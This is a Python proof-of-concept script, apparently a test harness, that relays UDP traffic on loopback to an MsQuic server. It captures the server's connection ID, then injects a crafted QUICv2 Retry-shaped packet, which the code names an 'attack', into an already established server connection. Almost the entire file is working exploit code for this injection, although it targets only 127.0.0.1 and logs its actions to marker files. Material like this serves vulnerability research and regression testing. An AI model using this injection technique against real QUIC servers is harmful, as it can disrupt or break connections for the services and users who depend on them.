#!/usr/bin/env python3
"""Loopback relay: inject a QUICv2 Retry-shaped datagram into an established MsQuic server connection."""

import argparse
import pathlib
import socket
import time

V2 = bytes.fromhex("6b3343cf")


def parse_long_header_scid(packet: bytes) -> bytes | None:
    # Long Header: first byte, Version(4), DCID Length, DCID, SCID Length, SCID.
    if len(packet) < 7 or not (packet[0] & 0x80):
        return None
    dcil = packet[5]
    if dcil > 20:
        return None
    scil_offset = 6 + dcil
    if scil_offset >= len(packet):
        return None
    scil = packet[scil_offset]
    start = scil_offset + 1
    end = start + scil
    if scil > 20 or end > len(packet):
        return None
    return packet[start:end]


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--marker", required=True)
    parser.add_argument("--injection-marker", required=True)
    parser.add_argument("--listen", type=int, default=4567)
    parser.add_argument("--upstream", type=int, default=4568)
    args = parser.parse_args()

    marker = pathlib.Path(args.marker)
    injection_marker = pathlib.Path(args.injection_marker)
    upstream = ("127.0.0.1", args.upstream)

    relay = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay.bind(("127.0.0.1", args.listen))
    relay.settimeout(0.25)

    client = None
    server_cid = None
    server_long_headers = 0
    injected = False

    print(f"RELAY_READY={args.listen}->{args.upstream}", flush=True)

    try:
        while True:
            try:
                packet, peer = relay.recvfrom(65535)
            except socket.timeout:
                packet = None
                peer = None

            if packet is not None and peer == upstream:
                # Capture the server's SCID from its first long-header response.
                if server_cid is None and packet and (packet[0] & 0x80):
                    candidate = parse_long_header_scid(packet)
                    if candidate:
                        server_cid = candidate
                        server_long_headers += 1
                        print(f"SERVER_SCID={server_cid.hex()} LEN={len(server_cid)}", flush=True)
                elif packet and (packet[0] & 0x80):
                    server_long_headers += 1

                if client is not None:
                    relay.sendto(packet, client)

            elif packet is not None:
                client = peer
                relay.sendto(packet, upstream)

            # Wait until the managed client has completed QUIC+TLS and the
            # server's routing CID is known. Reuse the relay's established
            # server-facing UDP 5-tuple to reach that exact server connection.
            if not injected and marker.exists() and server_cid:
                attack = b"\x80" + V2 + bytes([len(server_cid)]) + server_cid + b"\x00"
                relay.sendto(attack, upstream)
                injection_marker.write_text(
                    f"packet={attack.hex()}\n"
                    f"server_dcid={server_cid.hex()}\n"
                    f"server_tuple=127.0.0.1:{args.upstream}\n"
                    f"relay_source=127.0.0.1:{args.listen}\n",
                    encoding="ascii",
                )
                injected = True
                print(
                    f"INJECTED_SERVER packet={attack.hex()} "
                    f"dcid={server_cid.hex()} source=127.0.0.1:{args.listen}",
                    flush=True,
                )

    except KeyboardInterrupt:
        return 0
    finally:
        relay.close()


if __name__ == "__main__":
    raise SystemExit(main())
